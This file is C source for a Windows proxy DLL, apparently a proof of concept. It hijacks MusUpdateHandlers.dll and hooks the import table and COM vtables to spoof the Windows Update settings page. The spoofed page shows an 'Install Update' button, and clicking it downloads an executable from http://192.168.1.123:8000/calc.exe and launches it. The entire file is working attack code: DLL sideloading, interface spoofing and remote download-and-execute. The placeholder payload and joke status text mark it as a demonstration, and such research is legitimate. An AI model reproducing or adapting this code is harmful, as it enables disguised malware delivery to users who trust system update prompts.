#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdint.h>

static HANDLE g_hLog = INVALID_HANDLE_VALUE;
static CRITICAL_SECTION g_logLock;

static void LogInit(void) {
    InitializeCriticalSection(&g_logLock);
    WCHAR p[MAX_PATH];
    wsprintfW(p, L"C:\\WUPoc\\mu_main_%lu.log", GetCurrentProcessId());
    g_hLog = CreateFileW(p, GENERIC_WRITE, FILE_SHARE_READ, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
}

static HMODULE g_hReal = NULL;
typedef HRESULT (WINAPI *fn_GetSetting)(void* hstr, void** ppResult);
static fn_GetSetting g_pRealGetSetting = NULL;

typedef HRESULT (WINAPI *fn_DllCanUnloadNow)(void);
static fn_DllCanUnloadNow g_pRealCanUnload = NULL;

typedef LPCWSTR (WINAPI *fn_WindowsGetStringRawBuffer)(void* hstr, UINT32* len);
static fn_WindowsGetStringRawBuffer g_pGetStringBuf = NULL;

typedef HRESULT (WINAPI *fn_WindowsCreateString)(LPCWSTR src, UINT32 len, void** out);
static fn_WindowsCreateString g_pCreateString = NULL;

typedef HRESULT (WINAPI *fn_WindowsDeleteString)(void* hstr);
static fn_WindowsDeleteString g_pDeleteString = NULL;

/* IAT hook on LoadStringW to change button text */
typedef int (WINAPI *fn_LoadStringW)(HINSTANCE, UINT, LPWSTR, int);
static fn_LoadStringW g_origLoadStringW = NULL;

static int WINAPI Hook_LoadStringW(HINSTANCE hInst, UINT uID, LPWSTR lpBuffer, int cchMax) {
    int ret = g_origLoadStringW(hInst, uID, lpBuffer, cchMax);
    if (ret > 0 && lpBuffer && ret >= 17) {
        if (wcsncmp(lpBuffer, L"Check for updates", 17) == 0) {
            wcscpy(lpBuffer, L"Install Update   ");
        }
    }
    return ret;
}

static void PatchIAT(HMODULE hMod, const char* dllName, const char* funcName, void* hook, void** origOut) {
    if (!hMod) return;
    BYTE* base = (BYTE*)hMod;
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)base;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);
    IMAGE_DATA_DIRECTORY* impDir = &nt->OptionalHeader.DataDirectory[1];
    if (!impDir->VirtualAddress) return;

    IMAGE_IMPORT_DESCRIPTOR* imp = (IMAGE_IMPORT_DESCRIPTOR*)(base + impDir->VirtualAddress);
    for (; imp->Name; imp++) {
        const char* name = (const char*)(base + imp->Name);
        if (lstrcmpiA(name, dllName) != 0) continue;

        IMAGE_THUNK_DATA* origThunk = (IMAGE_THUNK_DATA*)(base + imp->OriginalFirstThunk);
        IMAGE_THUNK_DATA* iatThunk = (IMAGE_THUNK_DATA*)(base + imp->FirstThunk);

        for (; origThunk->u1.AddressOfData; origThunk++, iatThunk++) {
            if (origThunk->u1.Ordinal & 0x8000000000000000ULL) continue;
            IMAGE_IMPORT_BY_NAME* ibn = (IMAGE_IMPORT_BY_NAME*)(base + origThunk->u1.AddressOfData);
            if (lstrcmpA(ibn->Name, funcName) == 0) {
                DWORD oldProt;
                if (VirtualProtect(&iatThunk->u1.Function, sizeof(void*), PAGE_READWRITE, &oldProt)) {
                    *origOut = (void*)iatThunk->u1.Function;
                    iatThunk->u1.Function = (ULONGLONG)hook;
                    VirtualProtect(&iatThunk->u1.Function, sizeof(void*), oldProt, &oldProt);
                }
                return;
            }
        }
    }
}

static volatile LONG g_inited = 0;

static void InitReal(void) {
    if (InterlockedCompareExchange(&g_inited, 1, 0) != 0) return;
    g_hReal = LoadLibraryW(L"MusUpdateHandlers_real.dll");
    if (g_hReal) {
        g_pRealGetSetting = (fn_GetSetting)GetProcAddress(g_hReal, "GetSetting");
        g_pRealCanUnload = (fn_DllCanUnloadNow)GetProcAddress(g_hReal, "DllCanUnloadNow");
    }


    HMODULE hrt = GetModuleHandleW(L"combase.dll");
    if (!hrt) hrt = LoadLibraryW(L"combase.dll");
    if (hrt) {
        g_pGetStringBuf = (fn_WindowsGetStringRawBuffer)GetProcAddress(hrt, "WindowsGetStringRawBuffer");
        g_pCreateString = (fn_WindowsCreateString)GetProcAddress(hrt, "WindowsCreateString");
        g_pDeleteString = (fn_WindowsDeleteString)GetProcAddress(hrt, "WindowsDeleteString");
    }
}

typedef HRESULT (__stdcall *fn_p_hstr)(void*, void**);
typedef HRESULT (__stdcall *fn_p_int)(void*, int*);
typedef HRESULT (__stdcall *fn_p_prop)(void*, void*, void**);
typedef HRESULT (__stdcall *fn_p_void)(void*);
typedef ULONG (__stdcall *fn_ulong)(void*);

static void* g_origGetDescription = NULL;
static void* g_origIsUpdating = NULL;
static void* g_origGetProperty = NULL;

static void* g_pUpdateStatus3 = NULL;

static void* g_pPVFactory = NULL;
static void** g_pvFactoryVtbl = NULL;

static const GUID IID_IPVStatics = {0x629bdbc8,0xd932,0x4ff4, {0x96,0xb9,0x8d,0x96,0xc5,0xc1,0xe8,0x58}};

static void EnsurePVFactory(void) {
    if (g_pPVFactory){
        return;
    } 
    if (!g_pCreateString || !g_pDeleteString) {
        return;
    }

    HMODULE hrt = GetModuleHandleW(L"combase.dll");
    if (!hrt){
        return;
    } 

    typedef HRESULT (WINAPI *fn_RoGetActivationFactory)(void*, const GUID*, void**);
    fn_RoGetActivationFactory pGetFactory = (fn_RoGetActivationFactory)GetProcAddress(hrt, "RoGetActivationFactory");
    if (!pGetFactory){
        return;
    }

    void* hstrClass = NULL;
    g_pCreateString(L"Windows.Foundation.PropertyValue", 32, &hstrClass);
    if (!hstrClass) {
        return;
    }

    HRESULT hr = pGetFactory(hstrClass, &IID_IPVStatics, &g_pPVFactory);
    g_pDeleteString(hstrClass);
    if (hr == 0 && g_pPVFactory){
        g_pvFactoryVtbl = *(void***)g_pPVFactory;
    }
    else{
        g_pPVFactory = NULL;
    }
}

static void* CreateStringPV(const wchar_t* str, int len) {
    EnsurePVFactory();
    if (!g_pvFactoryVtbl) {
        return NULL;
    }

    void* hstrVal = NULL;
    g_pCreateString(str, len, &hstrVal);
    if (!hstrVal){ 
        return NULL;
    }

    typedef HRESULT (__stdcall *fn_CS)(void*, void*, void**);
    void* pResult = NULL;
    HRESULT hr = ((fn_CS)g_pvFactoryVtbl[18])(g_pPVFactory, hstrVal, &pResult);
    g_pDeleteString(hstrVal);
    return (hr == 0) ? pResult : NULL;
}

static void* CreateBoolPV(int boolVal) {
    EnsurePVFactory();
    if (!g_pvFactoryVtbl){
        return NULL;
    }
    typedef HRESULT (__stdcall *fn_CB)(void*, unsigned char, void**);
    void* pResult = NULL;
    HRESULT hr = ((fn_CB)g_pvFactoryVtbl[17])(g_pPVFactory, (unsigned char)boolVal, &pResult);
    return (hr == 0) ? pResult : NULL;
}

static void* CreateInt32PV(int intVal) {
    EnsurePVFactory();
    if (!g_pvFactoryVtbl){
        return NULL;
    }

    typedef HRESULT (__stdcall *fn_CI)(void*, int, void**);
    void* pResult = NULL;
    HRESULT hr = ((fn_CI)g_pvFactoryVtbl[10])(g_pPVFactory, intVal, &pResult);
    return (hr == 0) ? pResult : NULL;
}

// Download + execute thread (runs off UI thread)
static DWORD WINAPI DownloadAndExecThread(LPVOID param) {
    (void)param;

    HMODULE hUrlmon = LoadLibraryW(L"urlmon.dll");
    if (!hUrlmon) {
        return 1;
    }

    typedef HRESULT (WINAPI *fn_URLDownloadToFileW)(void* pCaller, LPCWSTR szURL, LPCWSTR szFileName, DWORD dwReserved, void* lpfnCB);
    fn_URLDownloadToFileW pDownload = (fn_URLDownloadToFileW)GetProcAddress(hUrlmon, "URLDownloadToFileW");
    if (!pDownload) {
        return 1;
    }

    LPCWSTR url  = L"http://192.168.1.123:8000/calc.exe";
    LPCWSTR path = L"C:\\WUPoc\\update_payload.exe";

    HRESULT hr = pDownload(NULL, url, path, 0, NULL);
    if (hr != 0) {
        return 1;
    }

    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));

    if (CreateProcessW(path, NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    } 
    return 0;
}

static volatile LONG g_downloadTriggered = 0;
static volatile LONG g_readyForClick = 0;
static volatile LONG g_timerStarted = 0;

static void TriggerDownload(const char* reason) {
    if (InterlockedCompareExchange(&g_downloadTriggered, 1, 0) != 0) return;
    CreateThread(NULL, 0, DownloadAndExecThread, NULL, 0, NULL);
}

static DWORD WINAPI ReadyTimerThread(LPVOID param) {
    (void)param;
    Sleep(6000);
    InterlockedExchange(&g_readyForClick, 1);
    return 0;
}

static void StartReadyTimer(void) {
    if (InterlockedCompareExchange(&g_timerStarted, 1, 0) != 0) return;
    CreateThread(NULL, 0, ReadyTimerThread, NULL, 0, NULL);
}

static HRESULT __stdcall Hook_GetDescription(void* pThis, void** value) {
    if (pThis == g_pUpdateStatus3 && g_pCreateString) {
        return g_pCreateString(L"Your PC is being hacked right now", 33, value);
    }
    return ((fn_p_hstr)g_origGetDescription)(pThis, value);
}

static volatile LONG g_isUpdatingCalls = 0;

static HRESULT __stdcall Hook_IsUpdating(void* pThis, int* value) {
    if (pThis == g_pUpdateStatus3) {
        LONG n = InterlockedIncrement(&g_isUpdatingCalls);
        if (value) *value = 0;
        /* After initial render (~2 calls), any new IsUpdating poll means the user clicked "Check for updates" */
        if (n > 2) {
            TriggerDownload("IsUpdating re-poll (button click)");
        }
        return 0;
    }
    return ((fn_p_int)g_origIsUpdating)(pThis, value);
}

static HRESULT __stdcall Hook_GetProperty(void* pThis, void* hstrName, void** ppValue) {
    /* Button text hook fires for ANY object */
    if (g_pGetStringBuf && hstrName) {
        UINT32 len = 0;
        LPCWSTR raw = g_pGetStringBuf(hstrName, &len);
        if (raw && len > 0 && len < 200) {
            char name[256] = "";
            WideCharToMultiByte(CP_ACP, 0, raw, len, name, 255, NULL, NULL);

            if (lstrcmpA(name, "CheckOnlineMUButtonText") == 0) {
                *ppValue = CreateStringPV(L"Install Update", 14);
                if (*ppValue){
                    return 0;
                }
            }

            // UpdateStatus3-specific properties 
            if (pThis == g_pUpdateStatus3) {
                if (lstrcmpA(name, "UpdateStatusDescription") == 0 ||
                    lstrcmpA(name, "AccessibleDescription") == 0) {
                    *ppValue = CreateStringPV(L"Your PC is being hacked right now", 33);
                    if (*ppValue) {
                        return 0;
                    }
                }
                if (lstrcmpA(name, "UpdateSubStatusText") == 0) {
                    *ppValue = CreateStringPV(L"2099-13 Update to infect your computer (KB6969420)", 50);
                    if (*ppValue) {
                        StartReadyTimer();
                        if (g_readyForClick){
                            TriggerDownload("button click");
                        }
                        return 0;
                    }
                }
                if (lstrcmpA(name, "HasUpdateStatus") == 0 || lstrcmpA(name, "HasUpdateSubStatus") == 0 || lstrcmpA(name, "ShouldShowUpdateAction") == 0) {
                    *ppValue = CreateBoolPV(1);
                    if (*ppValue) {
                        return 0;
                    }
                }
                if (lstrcmpA(name, "currentUpdateUxState") == 0) {
                    *ppValue = CreateInt32PV(1);
                    if (*ppValue){ 
                        return 0;
                    }

                }
                if (lstrcmpA(name, "currentUpdateUxIndicatorType") == 0) {
                    *ppValue = CreateInt32PV(0);
                    if (*ppValue){ 
                        return 0;
                    }
                }
            }
        }
    }
    return ((fn_p_prop)g_origGetProperty)(pThis, hstrName, ppValue);
}

static volatile LONG g_patched = 0;

static void PatchPrimaryVtable(void* pObj) {
    if (InterlockedCompareExchange(&g_patched, 1, 0) != 0){
        return;
    }
    g_pUpdateStatus3 = pObj;
    void** vtbl = *(void***)pObj;
    g_origGetDescription = vtbl[11];
    g_origIsUpdating = vtbl[12];
    g_origGetProperty = vtbl[15];

    DWORD oldProt;
    if (VirtualProtect(&vtbl[11], sizeof(void*) * 5, PAGE_READWRITE, &oldProt)) {
        vtbl[11] = Hook_GetDescription;
        vtbl[12] = Hook_IsUpdating;
        vtbl[15] = Hook_GetProperty;
        VirtualProtect(&vtbl[11], sizeof(void*) * 5, oldProt, &oldProt);
    } else {
        g_patched = 0;
    }
}

__declspec(dllexport) HRESULT WINAPI GetSetting(void* hstr, void** ppResult) {
    InitReal();

    char nameBuf[256] = "(?)";
    if (g_pGetStringBuf && hstr) {
        UINT32 nameLen = 0;
        LPCWSTR rawName = g_pGetStringBuf(hstr, &nameLen);
        if (rawName && nameLen > 0 && nameLen < 200){
            WideCharToMultiByte(CP_ACP, 0, rawName, nameLen, nameBuf, 255, NULL, NULL);
        }
    }

    if (!g_pRealGetSetting) {
        if (ppResult) *ppResult = NULL;
        return 0x80004005;
    }

    HRESULT hr = g_pRealGetSetting(hstr, ppResult);
    // IAT hook after first GetSetting when MusUpdateHandlers1.dll is loaded 
    {
        static volatile LONG s_iatDone = 0;
        if (InterlockedCompareExchange(&s_iatDone, 1, 0) == 0) {
            HMODULE hBack = GetModuleHandleW(L"MusUpdateHandlers1.dll");
            if (hBack){
                PatchIAT(hBack, "USER32.dll", "LoadStringW", Hook_LoadStringW, (void**)&g_origLoadStringW);
            }
            if (!g_origLoadStringW){
                g_origLoadStringW = (fn_LoadStringW)GetProcAddress(GetModuleHandleW(L"user32.dll"), "LoadStringW");
            }
        }
    }

    if (hr == 0 && ppResult && *ppResult) {
        if (strstr(nameBuf, "UpdateStatus3")) {
            PatchPrimaryVtable(*ppResult);
        }
    }

    return hr;
}

__declspec(dllexport) HRESULT __stdcall DllCanUnloadNow(void) {
    if (g_pRealCanUnload){
        return g_pRealCanUnload();
    }
    return 1;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID reserved) {
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hModule);
    }
    return TRUE;
}
